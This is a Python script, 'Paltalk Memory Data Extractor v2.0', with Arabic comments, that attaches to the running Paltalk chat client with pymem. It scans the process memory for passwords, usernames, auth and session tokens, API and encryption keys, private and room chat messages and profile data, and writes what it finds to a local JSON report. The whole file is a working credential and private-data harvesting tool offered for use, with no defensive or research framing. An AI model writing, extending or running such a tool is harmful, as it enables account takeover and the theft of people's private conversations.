#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import time
import os
import sys

# إضافة مسار core إلى مسار الاستيراد
sys.path.append('core')

try:
    from pymem import Pymem
    from pymem.exception import ProcessNotFound
    
    class MemoryDataExtractor:
        def __init__(self, process_name):
            self.process_name = process_name
            self.pm = None
            self.is_attached = False
            self.extracted_data = {
                'passwords': [],
                'usernames': [],
                'emails': [],
                'tokens': [],
                'api_keys': [],
                'session_ids': [],
                'user_profiles': [],
                'chat_messages': [],
                'room_data': [],
                'credentials': []
            }

        def attach(self):
            """محاولة الاتصال بعملية البالتوك في الذاكرة"""
            try:
                self.pm = Pymem(self.process_name)
                self.is_attached = True
                print(f"[+] Attached to {self.process_name} (PID: {self.pm.process_id})")
                return True
            except ProcessNotFound:
                print(f"[-] {self.process_name} is not running. Please start Paltalk.")
                return False
            except Exception as e:
                print(f"[!] Access Denied! Please run this tool as Administrator. Error: {e}")
                return False

        def extract_string_at_address(self, address, max_length=100):
            """استخراج سلسلة نصية من عنوان الذاكرة"""
            try:
                # قراءة البيانات من الذاكرة
                data = self.pm.read_bytes(address, max_length)
                # البحث عن نهاية السلسلة (null terminator)
                null_pos = data.find(b'\x00')
                if null_pos != -1:
                    data = data[:null_pos]
                # فك الترميز
                try:
                    return data.decode('utf-8', errors='ignore')
                except:
                    return data.decode('latin-1', errors='ignore')
            except Exception as e:
                print(f"[-] Error reading memory at {hex(address)}: {e}")
                return None

        def extract_credentials_from_memory(self):
            """استخراج بيانات الاعتماد من الذاكرة"""
            print("[*] Scanning memory for credentials...")
            
            credential_patterns = [
                (b'password', "Password"),
                (b'username', "Username"),
                (b'email', "Email"),
                (b'login', "Login"),
                (b'credential', "Credential"),
                (b'auth_token', "Auth Token"),
                (b'session_id', "Session ID"),
                (b'api_key', "API Key"),
                (b'user_token', "User Token")
            ]
            
            for pattern, pattern_name in credential_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"[+] Found {len(addresses)} {pattern_name} patterns")
                        for addr in addresses[:5]:  # حد أقصى 5 عناوين لكل نمط
                            # استخراج البيانات المحيطة
                            string_data = self.extract_string_at_address(addr + len(pattern), 50)
                            if string_data:
                                credential = {
                                    'type': pattern_name,
                                    'address': hex(addr),
                                    'data': string_data,
                                    'extraction_time': time.ctime()
                                }
                                self.extracted_data['credentials'].append(credential)
                                print(f"  [+] {pattern_name}: {string_data[:30]}...")
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")

        def extract_user_data_from_memory(self):
            """استخراج بيانات المستخدم من الذاكرة"""
            print("[*] Scanning memory for user data...")
            
            user_patterns = [
                (b'user_profile', "User Profile"),
                (b'user_data', "User Data"),
                (b'profile_info', "Profile Info"),
                (b'nickname', "Nickname"),
                (b'display_name', "Display Name"),
                (b'user_id', "User ID"),
                (b'member_id', "Member ID")
            ]
            
            for pattern, pattern_name in user_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"[+] Found {len(addresses)} {pattern_name} patterns")
                        for addr in addresses[:3]:  # حد أقصى 3 عناوين
                            # استخراج البيانات المحيطة
                            string_data = self.extract_string_at_address(addr + len(pattern), 100)
                            if string_data:
                                user_data = {
                                    'type': pattern_name,
                                    'address': hex(addr),
                                    'data': string_data,
                                    'extraction_time': time.ctime()
                                }
                                self.extracted_data['user_profiles'].append(user_data)
                                print(f"  [+] {pattern_name}: {string_data[:50]}...")
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")

        def extract_chat_data_from_memory(self):
            """استخراج بيانات الدردشة من الذاكرة"""
            print("[*] Scanning memory for chat data...")
            
            chat_patterns = [
                (b'private_message', "Private Message"),
                (b'room_message', "Room Message"),
                (b'chat_message', "Chat Message"),
                (b'message_content', "Message Content"),
                (b'text_message', "Text Message"),
                (b'conversation', "Conversation")
            ]
            
            for pattern, pattern_name in chat_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"[+] Found {len(addresses)} {pattern_name} patterns")
                        for addr in addresses[:3]:  # حد أقصى 3 عناوين
                            # استخراج البيانات المحيطة
                            string_data = self.extract_string_at_address(addr + len(pattern), 200)
                            if string_data:
                                message = {
                                    'type': pattern_name,
                                    'address': hex(addr),
                                    'content': string_data,
                                    'extraction_time': time.ctime()
                                }
                                self.extracted_data['chat_messages'].append(message)
                                print(f"  [+] {pattern_name}: {string_data[:80]}...")
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")

        def extract_room_data_from_memory(self):
            """استخراج بيانات الغرف من الذاكرة"""
            print("[*] Scanning memory for room data...")
            
            room_patterns = [
                (b'room_data', "Room Data"),
                (b'room_info', "Room Info"),
                (b'room_details', "Room Details"),
                (b'chat_room', "Chat Room"),
                (b'room_name', "Room Name"),
                (b'room_id', "Room ID"),
                (b'participants', "Participants")
            ]
            
            for pattern, pattern_name in room_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"[+] Found {len(addresses)} {pattern_name} patterns")
                        for addr in addresses[:3]:  # حد أقصى 3 عناوين
                            # استخراج البيانات المحيطة
                            string_data = self.extract_string_at_address(addr + len(pattern), 150)
                            if string_data:
                                room = {
                                    'type': pattern_name,
                                    'address': hex(addr),
                                    'data': string_data,
                                    'extraction_time': time.ctime()
                                }
                                self.extracted_data['room_data'].append(room)
                                print(f"  [+] {pattern_name}: {string_data[:60]}...")
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")

        def extract_tokens_and_keys(self):
            """استخراج الرموز والمفاتيح من الذاكرة"""
            print("[*] Scanning memory for tokens and API keys...")
            
            token_patterns = [
                (b'auth_token', "Auth Token"),
                (b'access_token', "Access Token"),
                (b'user_token', "User Token"),
                (b'session_token', "Session Token"),
                (b'api_key', "API Key"),
                (b'secret_key', "Secret Key"),
                (b'encryption_key', "Encryption Key")
            ]
            
            for pattern, pattern_name in token_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"[+] Found {len(addresses)} {pattern_name} patterns")
                        for addr in addresses[:5]:  # حد أقصى 5 عناوين
                            # استخراج البيانات المحيطة (المفاتيح عادة ما تكون أطول)
                            string_data = self.extract_string_at_address(addr + len(pattern), 100)
                            if string_data and len(string_data) > 10:  # تصفية البيانات القصيرة
                                token = {
                                    'type': pattern_name,
                                    'address': hex(addr),
                                    'token': string_data,
                                    'length': len(string_data),
                                    'extraction_time': time.ctime()
                                }
                                self.extracted_data['tokens'].append(token)
                                print(f"  [+] {pattern_name}: {string_data[:40]}...")
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")

        def perform_comprehensive_extraction(self):
            """إجراء استخراج شامل لجميع أنواع البيانات"""
            print("\n" + "="*60)
            print("[+] STARTING COMPREHENSIVE MEMORY DATA EXTRACTION")
            print("="*60)
            
            if not self.attach():
                return False
            
            # بدء الاستخراج
            self.extract_credentials_from_memory()
            self.extract_user_data_from_memory()
            self.extract_chat_data_from_memory()
            self.extract_room_data_from_memory()
            self.extract_tokens_and_keys()
            
            # عرض النتائج
            self.display_extraction_results()
            
            # حفظ النتائج
            self.save_extraction_report()
            
            return True

        def display_extraction_results(self):
            """عرض نتائج الاستخراج"""
            print("\n" + "="*60)
            print("[+] MEMORY DATA EXTRACTION RESULTS")
            print("="*60)
            
            total_extracted = 0
            
            for category, data_list in self.extracted_data.items():
                if data_list:
                    print(f"\n[+] {category.upper().replace('_', ' ')}:")
                    print(f"    Found: {len(data_list)} items")
                    total_extracted += len(data_list)
                    
                    # عرض عينة من البيانات
                    for i, item in enumerate(data_list[:3]):  # عرض أول 3 عناصر
                        if 'data' in item:
                            print(f"    {i+1}. {item['type']} - {item['data'][:50]}...")
                        elif 'token' in item:
                            print(f"    {i+1}. {item['type']} - {item['token'][:40]}...")
                        elif 'content' in item:
                            print(f"    {i+1}. {item['type']} - {item['content'][:50]}...")
            
            print(f"\n[+] TOTAL EXTRACTED DATA: {total_extracted} items")
            
            if total_extracted == 0:
                print("[-] No hidden data found in memory at this time.")
                print("[!] This could mean:")
                print("    - Paltalk is not actively processing sensitive data")
                print("    - Data is encrypted or obfuscated in memory")
                print("    - Paltalk version uses different memory patterns")

        def save_extraction_report(self):
            """حفظ تقرير الاستخراج"""
            report_file = os.path.join("output", "memory_extraction_report.json")
            
            report = {
                'extraction_summary': {
                    'process_name': self.process_name,
                    'extraction_time': time.ctime(),
                    'total_items_extracted': sum(len(data_list) for data_list in self.extracted_data.values())
                },
                'extracted_data': self.extracted_data
            }
            
            try:
                with open(report_file, 'w', encoding='utf-8') as f:
                    import json
                    json.dump(report, f, ensure_ascii=False, indent=2)
                print(f"\n[+] Memory extraction report saved to: {report_file}")
            except Exception as e:
                print(f"[!] Error saving report: {e}")

    def main():
        print("""
    =============================================
    [+] Paltalk Memory Data Extractor v2.0
    [+] Advanced Memory-based Hidden Data Extraction
    [+] Extracts: Credentials, User Data, Chat Messages, Tokens
    =============================================
        """)
        
        # إنشاء مجلد الإخراج إذا لم يكن موجوداً
        if not os.path.exists("output"):
            os.makedirs("output")
        
        # إنشاء كائن مستخرج البيانات
        extractor = MemoryDataExtractor("Paltalk.exe")
        
        # إجراء الاستخراج الشامل
        success = extractor.perform_comprehensive_extraction()
        
        if success:
            print("\n[+] Memory data extraction completed successfully!")
        else:
            print("\n[!] Memory data extraction failed.")
            print("[!] Please ensure Paltalk is running and try again.")

    if __name__ == "__main__":
        main()

except ImportError as e:
    print(f"[!] Required library not found: {e}")
    print("[!] Please install required libraries:")
    print("    pip install pymem")
    sys.exit(1)
except Exception as e:
    print(f"[!] Unexpected error: {e}")
    sys.exit(1)